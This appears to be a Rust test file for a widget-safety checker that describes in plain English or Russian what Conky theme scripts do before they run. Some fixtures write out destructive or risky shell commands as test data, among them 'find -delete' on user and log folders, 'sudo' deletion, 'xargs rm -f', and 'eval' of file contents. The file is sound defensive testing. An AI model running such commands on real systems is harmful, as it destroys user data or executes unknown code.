            "#!/bin/bash\nmonths=(\n  \"Morning Star\"     # January\n  \"Sun's Dawn\"       # February\n)\nday=$(date +%-d)\nmonth_index=$(($(date +%-m) - 1))\necho \"${months[$month_index]} $day\"\n",
        ),
        (
            &format!("{SKYRIM}/scripts/skyrim_temp.sh"),
            "#!/bin/bash\ntry_hwmon_raw() {\n  for hw in /sys/class/hwmon/hwmon*; do\n    case \"$(cat \"$hw/name\" 2>/dev/null)\" in\n      coretemp|k10temp|zenpower)\n        echo $(( $(cat \"$hw/temp1_input\") / 1000 ))\n        return 0\n        ;;\n    esac\n  done\n}\nfor strategy in try_hwmon_raw; do\n  result=\"$($strategy)\"\ndone\nsensors 2>/dev/null | grep Tctl\n",
        ),
        (
            &format!("{SKYRIM}/scripts/skyrim_bodytemp.sh"),
            "#!/bin/bash\nSCRIPT_DIR=\"$(cd \"$(dirname \"${BASH_SOURCE[0]}\")\" && pwd)\"\ncpu=\"$(\"$SCRIPT_DIR/skyrim_temp.sh\")\"\necho \"$cpu\"\n",
        ),
        (
            &format!("{SKYRIM}/scripts/skyrim_net.sh"),
            "#!/bin/bash\nIFACE=\"$(ip route 2>/dev/null | awk '/^default/ {print $5; exit}')\"\nR1=$(cat \"/sys/class/net/$IFACE/statistics/rx_bytes\")\nsleep 1\ndown=$(( (R2 - R1) / 1024 ))\necho \"${down}KB/s\"\n",
        ),
    ])
}

#[test]
fn question_says_in_words_what_each_skyrim_file_does() {
    let _lang = i18n_pin::en();
    let m = skyrim_machine();
    let q = cs::start_ask(&m, &ctx(), SKYRIM).expect("вопрос обязателен");
    let line = |file: &str| {
        q.text
            .lines()
            .find(|l| l.starts_with(&format!("• {file}: ")))
            .unwrap_or_else(|| panic!("нет строки о {file} в:\n{}", q.text))
            .to_string()
    };
    assert_eq!(
        line("start.sh"),
        "• start.sh: stops running programs; runs scripts: scripts/*.sh; starts Conky windows: conky.conf; writes files in the temporary folder, in its own folder."
    );
    assert_eq!(
        line("scripts/skyrim_gpu.sh"),
        "• scripts/skyrim_gpu.sh: starts programs: nvidia-smi."
    );
    assert_eq!(
        line("scripts/skyrim_weather.sh"),
        "• scripts/skyrim_weather.sh: downloads from the internet (wttr.in)."
    );
    assert_eq!(
        line("scripts/skyrim_date.sh"),
        "• scripts/skyrim_date.sh: only reads and formats data, starts no other programs."
    );
    assert_eq!(
        line("scripts/skyrim_net.sh"),
        "• scripts/skyrim_net.sh: starts programs: ip."
    );
    // `case` labels are not programs, the script's own functions are not either.
    assert_eq!(
        line("scripts/skyrim_temp.sh"),
        "• scripts/skyrim_temp.sh: starts programs: sensors."
    );
    assert_eq!(
        line("scripts/skyrim_bodytemp.sh"),
        "• scripts/skyrim_bodytemp.sh: runs scripts: scripts/skyrim_temp.sh."
    );
    assert_eq!(
        line("lua/skyrim_anim.lua"),
        "• lua/skyrim_anim.lua: runs scripts: scripts/skyrim_gpu.sh, scripts/skyrim_weather.sh, scripts/skyrim_date.sh."
    );
    // No raw lines of code, assignments or control words in the text itself.
    for raw in [
        "OLD_PID=",
        "if [[",
        "then",
        "kill -TERM",
        "\"$s\"",
        "Morning Star",
        "(start.sh)",
    ] {
        assert!(!q.text.contains(raw), "«{raw}» в тексте:\n{}", q.text);
    }
    // The raw commands are in the folded details, grouped by file, without
    // assignments and control words.
    assert!(
        q.details
            .contains("start.sh:\n    kill -0 \"$OLD_PID\" 2>/dev/null\n"),
        "{}",
        q.details
    );
    assert!(
        q.details.contains("echo $$ > \"$LOCK_FILE\""),
        "{}",
        q.details
    );
    assert!(
        q.details
            .contains("curl -fsS --max-time 3 \"$weather_url\""),
        "{}",
        q.details
    );
    for raw in [
        "OLD_PID=",
        "if [[",
        "fi\n",
        "LOCK_FILE=\"",
        "Morning Star",
        "get_nvidia",
        "command -v",
    ] {
        assert!(
            !q.details.contains(raw),
            "«{raw}» в подробностях:\n{}",
            q.details
        );
    }
    // The tuple form says the same.
    assert_eq!(
        cs::start_question(&m, &ctx(), SKYRIM).map(|(_, t)| t),
        Some(q.text.clone())
    );
}

#[test]
fn question_in_words_is_russian_in_russian() {
    let _lang = i18n_pin::ru();
    let m = skyrim_machine();
    let q = cs::start_ask(&m, &ctx(), SKYRIM).unwrap();
    for part in [
        "останавливает запущенные программы",
        "скачивает из интернета (wttr.in)",
        "запускает программы: nvidia-smi",
    ] {
        assert!(q.text.contains(part), "нет «{part}» в:\n{}", q.text);
    }
    assert!(!cs::details_label().is_ascii(), "{}", cs::details_label());
}

/// A widget with a compiled program inside, called from Lua through a variable
/// (the youtube-music widget: `files/bin/wnpcli`, ELF).
fn music_machine() -> Machine {
    let base = format!("{ROOT}/music");
    let m = Machine::new(&[
        (&format!("{base}/files/config/conky.conf"), "conky.config = {\n  lua_load = './music-panel.lua',\n}\nconky.text = [[]]\n"),
        (
            &format!("{base}/files/config/music-panel.lua"),
            "local cfg = { cli = '@WNPCLI@' }\nlocal handle = io.popen(\n  cfg.cli .. \" --format=\" .. shell_quote(format) ..\n  \" metadata 2>/dev/null\", \"r\"\n)\n",
        ),
        (&format!("{base}/files/bin/youtube-music-conky"), "#!/bin/sh\nconky -c \"$HOME/.config/conky/youtube-music/conky.conf\" &\n"),
        (&format!("{base}/README.md"), "# Music\n"),
    ]);
    let mut elf = b"\x7fELF\x02\x01\x01\0".to_vec();
    elf.extend(std::iter::repeat_n(0xffu8, 64));
    m.put_bytes(&format!("{base}/files/bin/wnpcli"), elf);
    m.put_bytes(
        &format!("{base}/files/icon.png"),
        b"\x89PNG\r\n\x1a\n".to_vec(),
    );
    m
}

#[test]
fn programs_inside_the_widget_are_named_first() {
    let _lang = i18n_pin::en();
    let m = music_machine();
    let base = format!("{ROOT}/music");
    let progs = cs::widget_inside_programs(&m, &ctx(), "music");
    assert_eq!(
        progs,
        vec![
            cs::InsideProgram {
                path: format!("{base}/files/bin/wnpcli"),
                kind: cs::ProgramKind::Binary
            },
            cs::InsideProgram {
                path: format!("{base}/files/bin/youtube-music-conky"),
                kind: cs::ProgramKind::Script
            },
        ]
    );
    let q = cs::start_ask(&m, &ctx(), "music").expect("вопрос обязателен");
    let block = q
        .text
        .find("⚠️ The widget contains programs that will run on your computer:")
        .expect(&q.text);
    let files = q.text.find("What its files do:").expect(&q.text);
    assert!(
        block < files,
        "блок о программах — выше остальных пунктов:\n{}",
        q.text
    );
    assert!(
        q.text.contains("• wnpcli (files/bin/wnpcli) — a ready-made program: its code can't be read or checked."),
        "{}",
        q.text
    );
    assert!(q.text.contains("• youtube-music-conky (files/bin/youtube-music-conky) — a script that starts like a program."), "{}", q.text);
    // Replacing the program changes the fingerprint: an allowed widget asks again.
    assert!(cs::remember(&m, &ctx(), "music"));
    assert_eq!(cs::start_question(&m, &ctx(), "music"), None);
    let mut other = b"\x7fELF\x02\x01\x01\0".to_vec();
    other.extend(std::iter::repeat_n(0x11u8, 64));
    m.put_bytes(&format!("{base}/files/bin/wnpcli"), other);
    assert!(
        cs::start_question(&m, &ctx(), "music").is_some(),
        "подменённая программа — снова вопрос"
    );
}

/// The widget's name for the person comes from the store title it was
/// installed under, not from its folder (the owner's check of 28.11.2026:
/// "youtube-music-conky-1.0.0" on the screen map instead of "YouTube Conky").
#[test]
fn widget_is_called_by_its_store_title() {
    let _lang = i18n_pin::en();
    let m = music_machine();
    let base = format!("{ROOT}/music");
    assert_eq!(
        rexon_core::conky_scan::widget_display_title(&m, &ctx(), "music"),
        "music"
    );
    m.put(
        "/home/u/.config/rexon/ocs_installed.json",
        &format!(r#"{{"2363733": {{"name": "YouTube Conky", "rexon_type": "theme-conky", "paths": ["{base}"]}},
                    "1": {{"name": "Other", "paths": ["{ROOT}/other"]}}}}"#),
    );
    assert_eq!(
        rexon_core::conky_scan::widget_display_title(&m, &ctx(), "music"),
        "YouTube Conky"
    );
    let q = cs::start_ask(&m, &ctx(), "music").unwrap();
    assert!(q.text.contains("“YouTube Conky”"), "{}", q.text);
    // `theme.json` names it itself — that wins.
    m.put(
        &format!("{base}/theme.json"),
        r#"{"name": "YouTube Music"}"#,
    );
    assert_eq!(
        rexon_core::conky_scan::widget_display_title(&m, &ctx(), "music"),
        "YouTube Music"
    );
}

const CLEANER: &str = "/home/u/.config/conky/cleaner";

/// `find` with an action, `xargs` with a command and `eval` are not "text tools":
/// they delete, run commands or run code put together at run time, and the question
/// says so — in a settings file and in the theme's scripts alike.
#[test]
fn find_xargs_and_eval_are_described_by_what_they_run() {
    let _lang = i18n_pin::en();
    let m = Machine::new(&[
        (
            &format!("{CLEANER}/conky.conf"),
            "conky.config = {}\nconky.text = [[\n${execi 3600 find ~/Downloads -mtime +30 -delete}\n]]\n",
        ),
        (
            &format!("{CLEANER}/start.sh"),
            "#!/bin/bash\nconky -c conky.conf &\n",
        ),
        (&format!("{CLEANER}/scripts/a_delete.sh"), "#!/bin/bash\nfind ~/x -delete\n"),
        (
            &format!("{CLEANER}/scripts/b_exec.sh"),
            "#!/bin/bash\nfind /tmp/cache -name '*.png' -exec rm {} \\;\n",
        ),
        (
            &format!("{CLEANER}/scripts/c_pipe.sh"),
            "#!/bin/bash\nls ~/old | xargs -0 rm -f\n",
        ),
        (
            &format!("{CLEANER}/scripts/d_eval.sh"),
            "#!/bin/bash\ncmd=\"$(cat ~/cmd)\"\neval \"$cmd\"\n",
        ),
        (
            &format!("{CLEANER}/scripts/e_admin.sh"),
            "#!/bin/bash\nsudo -u root find /var/log -name '*.gz' -delete\n",
        ),
        (
            &format!("{CLEANER}/scripts/f_source.sh"),
            "#!/bin/bash\n. \"$(cat ~/plugin)\"\n",
        ),
        (
            &format!("{CLEANER}/scripts/g_harmless.sh"),
            "#!/bin/bash\nfind . -name '*.txt' | xargs\nfind ~/x -type f | xargs -n 1 basename\n",
        ),
    ]);
    let q = cs::start_ask(&m, &ctx(), CLEANER).expect("a question is required");
    let line = |file: &str| {
        q.text
            .lines()
            .find(|l| l.starts_with(&format!("• {file}: ")))
            .unwrap_or_else(|| panic!("no line about {file} in:\n{}", q.text))
            .to_string()
    };
    assert_eq!(
        line("conky.conf"),
        "• conky.conf: deletes files in the folder ~/Downloads."
    );
    assert_eq!(
        line("scripts/a_delete.sh"),
        "• scripts/a_delete.sh: deletes files in the folder ~/x."
    );
    assert_eq!(
        line("scripts/b_exec.sh"),
        "• scripts/b_exec.sh: deletes files in the temporary folder."
    );
    assert_eq!(
        line("scripts/c_pipe.sh"),
        "• scripts/c_pipe.sh: deletes files."
    );
    assert_eq!(
        line("scripts/d_eval.sh"),
        "• scripts/d_eval.sh: runs code it puts together while working: what exactly cannot be known in advance."
    );
    assert_eq!(
        line("scripts/e_admin.sh"),
        "• scripts/e_admin.sh: asks for administrator rights; deletes files in the folder /var/log."
    );
    assert_eq!(
        line("scripts/f_source.sh"),
        "• scripts/f_source.sh: runs code it puts together while working: what exactly cannot be known in advance."
    );
    assert_eq!(
        line("scripts/g_harmless.sh"),
        "• scripts/g_harmless.sh: only reads and formats data, starts no other programs."
    );
    for raw in [
        "find ~/x -delete",
        "-exec rm {}",
        "xargs -0 rm -f",
        "eval \"$cmd\"",
        "sudo -u root find",
    ] {
        assert!(q.details.contains(raw), "«{raw}» not in:\n{}", q.details);
    }
    assert!(!q.details.contains("xargs -n 1 basename"), "{}", q.details);
}

#[test]
fn find_xargs_and_eval_texts_are_russian_in_russian() {
    let _lang = i18n_pin::ru();
    let m = Machine::new(&[
        (
            &format!("{CLEANER}/start.sh"),
            "#!/bin/bash\nconky -c conky.conf &\n",
        ),
        (
            &format!("{CLEANER}/conky.conf"),
            "conky.text = [[${exec true}]]\n",
        ),
        (
            &format!("{CLEANER}/scripts/d_eval.sh"),
            "#!/bin/bash\neval \"$1\"\n",
        ),
    ]);
    let q = cs::start_ask(&m, &ctx(), CLEANER).expect("a question is required");
    let line = q
        .text
        .lines()
        .find(|l| l.contains("d_eval.sh"))
        .unwrap()
        .to_string();
    assert!(
        line.chars().any(|c| ('а'..='я').contains(&c)),
        "not translated: {line}"
    );
}

/// Redirections are files, not programs (LMDE check 08.12.2026, CorePulse): the
/// single-instance lock `exec 200>"$lock"` + `flock`, and a block written into a
/// file `} > "$tmp"`, gave «runs scripts: 200>…/.fan_sensors.lock; starts
/// programs: flock, >».
#[test]
fn redirections_are_neither_scripts_nor_programs() {
    let _lang = i18n_pin::en();
    let dir = "/home/u/.config/conky/pulse";
    let m = Machine::new(&[
        (
            &format!("{dir}/conky.conf"),
            "conky.config = {}\nconky.text = [[${time}]]\n",
        ),
        (
            &format!("{dir}/start.sh"),
            "#!/bin/bash\nDIR=\"$(cd \"$(dirname \"$0\")\" && pwd)\"\n\"${DIR}/scripts/fan.sh\" &\nexec conky -c \"${DIR}/conky.conf\"\n",
        ),
        (
            &format!("{dir}/scripts/fan.sh"),
            "#!/bin/bash\n\
             CACHE_DIR=\"$HOME/.config/conky/pulse/.runtime-cache\"\n\
             exec 200>\"${CACHE_DIR}/.fan_sensors.lock\"\n\
             flock -w 5 200 || exit 0\n\
             {\n  sensors\n} > \"${CACHE_DIR}/fans.txt\" 2>/dev/null\n\
             > \"${CACHE_DIR}/empty\"\n",
        ),
    ]);
    let q = cs::start_ask(&m, &ctx(), dir).expect("вопрос обязателен");
    let line = q
        .text
        .lines()
        .find(|l| l.starts_with("• scripts/fan.sh: "))
        .unwrap_or_else(|| panic!("нет строки о fan.sh в:\n{}", q.text))
        .to_string();
    assert_eq!(
        line,
        "• scripts/fan.sh: starts programs: flock, sensors; writes files in its own folder."
    );
}

/// A launch script of several windows: the question names every settings file
/// it brings up — the person allows exactly what starts ("jon conky
/// diagnostics", `startconky.sh`, LMDE check 08.12.2026).
#[test]
fn launcher_names_every_window_it_starts() {
    let _lang = i18n_pin::en();
    let dir = "/home/u/.config/conky/jon";
    let mut files: Vec<(String, String)> = ["clocksys", "net", "cpu", "drive", "background"]
        .iter()
        .map(|n| {
            (
                format!("{dir}/{n}.rc"),
                "conky.text = [[${time}]]\n".to_string(),
            )
        })
        .collect();
    files.push((
        format!("{dir}/startconky.sh"),
        "#!/bin/bash\n#execute this file to start conky\nconky -c ./clocksys.rc &\nsleep 3\n\
         conky -c ./net.rc &\nsleep 3\nconky -c ./cpu.rc &\nsleep 3\nconky -c ./drive.rc &\nsleep 3\n\
         conky -c ./background.rc &\n"
            .to_string(),
    ));
    let refs: Vec<(&str, &str)> = files
        .iter()
        .map(|(p, t)| (p.as_str(), t.as_str()))
        .collect();
    let m = Machine::new(&refs);
    let q = cs::start_ask(&m, &ctx(), dir).expect("сценарий — это код: вопрос обязателен");
    assert!(
        q.text.contains(
            "• startconky.sh: starts Conky windows: clocksys.rc, net.rc, cpu.rc, drive.rc, background.rc."
        ),
        "{}",
        q.text
    );
}
